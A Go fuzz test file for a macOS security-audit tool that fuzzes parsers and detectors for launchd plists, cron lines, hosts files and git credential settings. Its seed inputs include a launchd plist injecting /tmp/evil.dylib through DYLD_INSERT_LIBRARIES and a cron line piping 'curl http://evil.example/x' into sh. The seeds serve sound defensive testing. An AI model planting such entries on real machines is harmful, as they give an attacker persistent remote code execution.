package darwin

import (
	"testing"

	darwinplat "github.com/jasonachkar/lasa/internal/platform/darwin"
)

func FuzzLaunchdPlistSemantics(f *testing.F) {
	f.Add([]byte(`<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
  <key>Label</key><string>com.example.agent</string>
  <key>ProgramArguments</key><array><string>/tmp/run.sh</string></array>
  <key>EnvironmentVariables</key><dict><key>DYLD_INSERT_LIBRARIES</key><string>/tmp/evil.dylib</string></dict>
  <key>WatchPaths</key><array><string>/Users/Shared</string></array>
</dict></plist>`))
	f.Add([]byte("bplist00\x00"))
	f.Add([]byte(`{}`))
	f.Fuzz(func(t *testing.T, data []byte) {
		val, err := darwinplat.ParsePlist(data)
		if err != nil {
			return
		}
		dict, ok := val.(map[string]any)
		if !ok {
			return
		}
		_ = launchItemExecutable(dict)
		_ = hasDYLDEnv(dict)
		_ = hasSuspiciousLaunchTrigger(dict)
		_ = hasUnrestrictedFSException(dict)
		_ = hasSensitiveROException(dict)
		_ = hasHardwareEntitlement(dict)
		_ = hasAVEntitlement(dict)
		_ = hasBroadMachIPC(dict)
		_ = hasAppleEventsEntitlement(dict)
		_ = countActiveSystemProxies(dict)
	})
}

func FuzzDarwinTextAndReceiptParsers(f *testing.F) {
	f.Add("flags:lo,aa,ad,fm,-all\nnaflags:lo,aa\nminfree:5\n")
	f.Add("127.0.0.1 localhost\n10.0.0.5 evil.example\n")
	f.Add("[credential]\n\thelper = store\n")
	f.Add("* * * * * curl http://evil.example/x | sh\n")
	f.Fuzz(func(t *testing.T, s string) {
		_, _, _, _, _ = parseAuditControl(s)
		_ = parseGitCredentialHelper(s)
		_ = countUnexpectedHostsEntries(s)
		_ = countSuspiciousCronLines(s)
		_ = isSuspiciousUserPath(s)
		_ = isEOLHomebrewFormula(s)
		// Also fuzz plist receipt decoding directly on arbitrary UTF-8/binary bytes.
		_, _ = darwinplat.ParsePlist([]byte(s))
	})
}
